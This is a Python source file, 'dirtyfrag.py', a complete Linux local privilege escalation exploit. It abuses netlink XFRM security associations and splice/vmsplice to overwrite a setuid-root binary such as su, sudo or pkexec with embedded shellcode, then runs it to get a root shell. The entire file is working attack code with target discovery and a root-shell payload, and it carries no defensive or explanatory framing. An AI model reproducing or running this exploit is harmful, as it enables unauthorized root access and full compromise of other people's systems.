#!/usr/bin/env python3
# dirtyfrag.py — DirtyFrag LPE (ESP path), auto-target + fork fix
# Requires: Python 3.8+, Linux x86_64, stdlib only

import os, sys, struct, socket, ctypes, time, errno

libc = ctypes.CDLL("libc.so.6", use_errno=True)

# ---- constants ----
CLONE_NEWUSER = 0x10000000
CLONE_NEWNET  = 0x40000000
AF_NETLINK    = 16
NETLINK_XFRM  = 6
AF_INET       = 2
SOCK_DGRAM    = 2
IPPROTO_UDP   = 17
UDP_ENCAP = 100
UDP_ENCAP_ESPINUDP = 2
XFRM_MSG_NEWSA = 16
NLM_F_REQUEST  = 1
NLM_F_ACK      = 4
IPPROTO_ESP    = 50
XFRM_MODE_TRANSPORT = 0
XFRM_STATE_ESN = 0x80
XFRMA_ALG_AUTH_TRUNC = 20
XFRMA_ALG_CRYPT      = 2
XFRMA_ENCAP          = 4
XFRMA_REPLAY_ESN_VAL = 23
ENC_PORT     = 4500
SEQ_VAL      = 200
REPLAY_SEQ   = 100
PATCH_OFFSET = 0
PAYLOAD_LEN  = 192
ENTRY_OFFSET = 0x78

# splice/vmsplice argtypes — pointer args as void*
libc.splice.argtypes = [
    ctypes.c_int, ctypes.c_void_p, ctypes.c_int,
    ctypes.c_void_p, ctypes.c_size_t, ctypes.c_uint,
]
libc.splice.restype = ctypes.c_ssize_t
libc.vmsplice.argtypes = [
    ctypes.c_int, ctypes.c_void_p, ctypes.c_ulong, ctypes.c_uint,
]
libc.vmsplice.restype = ctypes.c_ssize_t

SHELL_ELF = bytes([
    0x7f,0x45,0x4c,0x46,0x02,0x01,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x02,0x00,0x3e,0x00,0x01,0x00,0x00,0x00,0x78,0x00,0x40,0x00,0x00,0x00,0x00,0x00,
    0x40,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00,0x40,0x00,0x38,0x00,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x01,0x00,0x00,0x00,0x05,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,0x40,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x40,0x00,0x00,0x00,0x00,0x00,
    0xb8,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0xb8,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x10,0x00,0x00,0x00,0x00,0x00,0x00,0x31,0xff,0x31,0xf6,0x31,0xc0,0xb0,0x6a,
    0x0f,0x05,0xb0,0x69,0x0f,0x05,0xb0,0x74,0x0f,0x05,0x6a,0x00,0x48,0x8d,0x05,0x12,
    0x00,0x00,0x00,0x50,0x48,0x89,0xe2,0x48,0x8d,0x3d,0x12,0x00,0x00,0x00,0x31,0xf6,
    0x6a,0x3b,0x58,0x0f,0x05,0x54,0x45,0x52,0x4d,0x3d,0x78,0x74,0x65,0x72,0x6d,0x00,
    0x2f,0x62,0x69,0x6e,0x2f,0x73,0x68,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
])
assert len(SHELL_ELF) == PAYLOAD_LEN

# ---- helpers ----
def bswap32(x):
    return struct.unpack("<I", struct.pack(">I", x & 0xFFFFFFFF))[0]

def a4_val(ip):
    return struct.unpack("<I", socket.inet_aton(ip))[0]

def write_proc(path, data):
    try:
        fd = os.open(path, os.O_WRONLY)
        os.write(fd, data.encode() if isinstance(data, str) else data)
        os.close(fd)
        return True
    except OSError:
        return False

class IoVec(ctypes.Structure):
    _fields_ = [("iov_base", ctypes.c_void_p), ("iov_len", ctypes.c_size_t)]

def rtattr_pack(attr_type, data):
    rta_len = 4 + len(data)
    pad = (-rta_len) & 3
    return struct.pack("<HH", rta_len, attr_type) + data + b"\x00" * pad

# ---- XFRM structs (224 bytes on x86_64) ----
class XfrmAddr(ctypes.Union):
    _fields_ = [("a4", ctypes.c_uint32), ("a6", ctypes.c_uint8 * 16)]

class XfrmSel(ctypes.Structure):
    _fields_ = [
        ("daddr", XfrmAddr), ("saddr", XfrmAddr),
        ("dport", ctypes.c_uint16), ("dport_mask", ctypes.c_uint16),
        ("sport", ctypes.c_uint16), ("sport_mask", ctypes.c_uint16),
        ("family", ctypes.c_uint16),
        ("prefixlen_d", ctypes.c_uint8), ("prefixlen_s", ctypes.c_uint8),
        ("proto", ctypes.c_uint8),
        ("ifindex", ctypes.c_int), ("user", ctypes.c_uint32),
    ]

class XfrmId(ctypes.Structure):
    _fields_ = [("daddr", XfrmAddr), ("spi", ctypes.c_uint32), ("proto", ctypes.c_uint8)]

class XfrmLftCfg(ctypes.Structure):
    _fields_ = [(f"f{i}", ctypes.c_uint64) for i in range(8)]

class XfrmLftCur(ctypes.Structure):
    _fields_ = [(f"f{i}", ctypes.c_uint64) for i in range(4)]

class XfrmStats(ctypes.Structure):
    _fields_ = [("replay_window", ctypes.c_uint32), ("replay", ctypes.c_uint32),
                ("integrity_failed", ctypes.c_uint32)]

class XfrmUsersaInfo(ctypes.Structure):
    _fields_ = [
        ("sel", XfrmSel), ("id", XfrmId), ("saddr", XfrmAddr),
        ("lft", XfrmLftCfg), ("curlft", XfrmLftCur), ("stats", XfrmStats),
        ("seq", ctypes.c_uint32), ("reqid", ctypes.c_uint32),
        ("family", ctypes.c_uint16), ("mode", ctypes.c_uint8),
        ("replay_window", ctypes.c_uint8), ("flags", ctypes.c_uint8),
    ]

# ============================================================
# Target discovery: find a setuid-root ELF we can overwrite
# ============================================================
def is_elf(path):
    try:
        with open(path, "rb") as f:
            return f.read(4) == b"\x7fELF"
    except OSError:
        return False

def find_suid_root_target(verbose=False):
    """Return first suitable setuid-root ELF path, or None."""
    candidates = [
        "/usr/bin/su", "/bin/su", "/sbin/su", "/usr/sbin/su",
        "/usr/bin/sudo",
        "/usr/bin/passwd",
        "/usr/bin/pkexec",
        "/usr/bin/chfn", "/usr/bin/chsh",
        "/usr/bin/newgrp", "/usr/bin/gpasswd",
        "/bin/mount", "/bin/umount",
        "/usr/bin/mount", "/usr/bin/umount",
    ]
    for p in candidates:
        try:
            st = os.stat(p)              # follows symlinks
            if not os.path.isfile(p):
                continue
            if not (st.st_mode & 0o4000):  # S_ISUID
                if verbose:
                    sys.stderr.write(f"[.] skip {p}: not setuid\n")
                continue
            if st.st_uid != 0:
                if verbose:
                    sys.stderr.write(f"[.] skip {p}: owner uid={st.st_uid}\n")
                continue
            if not is_elf(p):
                if verbose:
                    sys.stderr.write(f"[.] skip {p}: not ELF\n")
                continue
            if st.st_size < PAYLOAD_LEN:
                if verbose:
                    sys.stderr.write(f"[.] skip {p}: too small ({st.st_size}B)\n")
                continue
            # try opening read-only to confirm readability
            fd = os.open(p, os.O_RDONLY)
            os.close(fd)
            return p
        except OSError as e:
            if verbose:
                sys.stderr.write(f"[.] skip {p}: {e}\n")
    return None

# ============================================================
# userns/netns + XFRM (all in child process, fixed bytearray)
# ============================================================
def setup_userns(verbose=False):
    uid, gid = os.getuid(), os.getgid()
    if libc.unshare(CLONE_NEWUSER | CLONE_NEWNET) < 0:
        raise OSError(ctypes.get_errno(), "unshare")
    for path, val in [
        ("/proc/self/setgroups", "deny"),
        ("/proc/self/uid_map",   f"0 {uid} 1"),
        ("/proc/self/gid_map",   f"0 {gid} 1"),
    ]:
        if not write_proc(path, val):
            raise OSError(ctypes.get_errno(), f"write {path}")

    # bring lo up — fixed 40-byte buffer
    s = socket.socket(AF_INET, SOCK_DGRAM)
    try:
        ifr = ctypes.create_string_buffer(40)
        ifr.raw = b"lo" + b"\x00" * 38
        if libc.ioctl(s.fileno(), 0x8913, ifr) < 0:
            raise OSError(ctypes.get_errno(), "SIOCGIFFLAGS")
        flags = struct.unpack_from("<H", ifr.raw, 16)[0] | 0x41
        ifr[16] = flags & 0xFF
        ifr[17] = (flags >> 8) & 0xFF
        if libc.ioctl(s.fileno(), 0x8914, ifr) < 0:
            raise OSError(ctypes.get_errno(), "SIOCSIFFLAGS")
    finally:
        s.close()

def add_xfrm_sa(spi, seq_hi):
    if not isinstance(seq_hi, int):
        seq_hi = struct.unpack(">I", seq_hi)[0]
    sk = socket.socket(AF_NETLINK, socket.SOCK_RAW, NETLINK_XFRM)
    xsa = XfrmUsersaInfo()
    xsa.id.daddr.a4 = a4_val("127.0.0.1")
    xsa.id.spi = bswap32(spi)
    xsa.id.proto = IPPROTO_ESP
    xsa.saddr.a4 = a4_val("127.0.0.1")
    xsa.family = AF_INET
    xsa.mode = XFRM_MODE_TRANSPORT
    xsa.replay_window = 0
    xsa.reqid = 0x1234
    xsa.flags = XFRM_STATE_ESN
    for f in ("f0", "f1", "f2", "f3"):
        setattr(xsa.lft, f, 0xFFFFFFFFFFFFFFFF)
    xsa.sel.family = AF_INET
    xsa.sel.prefixlen_d = 32
    xsa.sel.prefixlen_s = 32
    xsa.sel.daddr.a4 = a4_val("127.0.0.1")
    xsa.sel.saddr.a4 = a4_val("127.0.0.1")

    attrs = b""
    attrs += rtattr_pack(XFRMA_ALG_AUTH_TRUNC,
        struct.pack("<64sII", b"hmac(sha256)".ljust(64, b"\0"), 32*8, 128) + b"\xAA"*32)
    attrs += rtattr_pack(XFRMA_ALG_CRYPT,
        struct.pack("<64sI", b"cbc(aes)".ljust(64, b"\0"), 16*8) + b"\xBB"*16)
    encap = (struct.pack("<H", UDP_ENCAP_ESPINUDP) +
             struct.pack(">H", ENC_PORT) +
             struct.pack(">H", ENC_PORT) +
             b"\x00\x00" + b"\x00"*16)
    attrs += rtattr_pack(XFRMA_ENCAP, encap)
    attrs += rtattr_pack(XFRMA_REPLAY_ESN_VAL,
        struct.pack("<IIIIII", 1, 0, REPLAY_SEQ, 0, seq_hi, 32) + b"\x00"*4)

    payload = ctypes.string_at(ctypes.addressof(xsa), ctypes.sizeof(xsa))
    nlmsg_len = 16 + len(payload) + len(attrs)
    msg = (struct.pack("<IHHII", nlmsg_len, XFRM_MSG_NEWSA,
                       NLM_F_REQUEST | NLM_F_ACK, 1, os.getpid())
           + payload + attrs)
    sk.send(msg)
    resp = sk.recv(4096)
    sk.close()
    if struct.unpack_from("<H", resp, 4)[0] == 2:
        err = struct.unpack_from("<i", resp, 16)[0]
        if err != 0:
            raise OSError(-err, f"XFRM_MSG_NEWSA: {os.strerror(-err)}")

def trigger_write(target, offset, spi):
    sk_recv = socket.socket(AF_INET, SOCK_DGRAM)
    sk_recv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sk_recv.bind(("127.0.0.1", ENC_PORT))
    sk_recv.setsockopt(IPPROTO_UDP, UDP_ENCAP, UDP_ENCAP_ESPINUDP)
    sk_send = socket.socket(AF_INET, SOCK_DGRAM)
    sk_send.connect(("127.0.0.1", ENC_PORT))
    fd = os.open(target, os.O_RDONLY)
    try:
        hdr = struct.pack(">II", spi, SEQ_VAL) + b"\xCC"*16
        p = os.pipe()
        try:
            buf = ctypes.create_string_buffer(hdr, len(hdr))
            iov = IoVec(ctypes.cast(buf, ctypes.c_void_p), len(hdr))
            if libc.vmsplice(p[1], ctypes.byref(iov), 1, 0) != len(hdr):
                return False
            off = ctypes.c_longlong(offset)
            if libc.splice(fd, ctypes.byref(off), p[1], None, 16, 0) != 16:
                return False
            total = 24 + 16
            if libc.splice(p[0], None, sk_send.fileno(), None, total, 0) != total:
                return False
        finally:
            os.close(p[0]); os.close(p[1])
        time.sleep(0.15)
        return True
    finally:
        os.close(fd); sk_send.close(); sk_recv.close()

# ============================================================
# Corruption — runs in child AFTER fork so parent keeps namespace
# ============================================================
def corrupt_child(target, verbose=False):
    setup_userns(verbose)
    time.sleep(0.1)
    if verbose:
        sys.stderr.write("[+] child: userns ready, installing SAs\n")
    for i in range(PAYLOAD_LEN // 4):
        add_xfrm_sa(0xDEADBE10 + i,
                    struct.unpack(">I", SHELL_ELF[i*4:i*4+4])[0])
    if verbose:
        sys.stderr.write(f"[+] child: installed {PAYLOAD_LEN//4} SAs, triggering\n")
    for i in range(PAYLOAD_LEN // 4):
        if not trigger_write(target, PATCH_OFFSET + i*4, 0xDEADBE10 + i):
            sys.stderr.write(f"[!] trigger #{i} failed\n")
            return False
    return True

def corrupt_forked(target, verbose=False):
    """Fork, corrupt in child, verify in parent (parent stays in original ns)."""
    pid = os.fork()
    if pid == 0:
        try:
            ok = corrupt_child(target, verbose)
        except Exception as e:
            if verbose:
                sys.stderr.write(f"[!] child exception: {e}\n")
            os._exit(2)
        os._exit(0 if ok else 1)
    _, status = os.waitpid(pid, 0)
    if not os.WIFEXITED(status) or os.WEXITSTATUS(status) != 0:
        return False
    with open(target, "rb") as f:
        f.seek(ENTRY_OFFSET)
        got = f.read(2)
    return got == b"\x31\xff"

# ============================================================
# main
# ============================================================
def check_userns():
    try:
        with open("/proc/sys/kernel/unprivileged_userns_clone") as f:
            return f.read().strip() == "1"
    except FileNotFoundError:
        return True

def main():
    verbose = "-v" in sys.argv or "--verbose" in sys.argv
    if os.getuid() == 0:
        os.execvp("bash", ["bash"])

    size = ctypes.sizeof(XfrmUsersaInfo)
    if size != 224:
        sys.stderr.write(f"[!] xfrm_usersa_info size = {size}, expected 224\n")
        return 1
    if not check_userns():
        sys.stderr.write("[!] kernel.unprivileged_userns_clone is 0\n")
        return 1

    target = find_suid_root_target(verbose)
    if not target:
        sys.stderr.write("[!] no usable setuid-root ELF target found\n")
        sys.stderr.write("[!] checked su/sudo/passwd/pkexec/mount/umount/...\n")
        return 1
    if verbose:
        sys.stderr.write(f"[+] target: {target}\n")

    if corrupt_forked(target, verbose):
        if verbose:
            sys.stderr.write(f"[+] {target} patched — exec'ing for root shell\n")
        try:
            os.execv(target, [os.path.basename(target)])
        except OSError as e:
            sys.stderr.write(f"[!] execv {target}: {e}\n")
            return 1
    sys.stderr.write("[!] ESP path failed\n")
    return 1

if __name__ == "__main__":
    sys.exit(main())
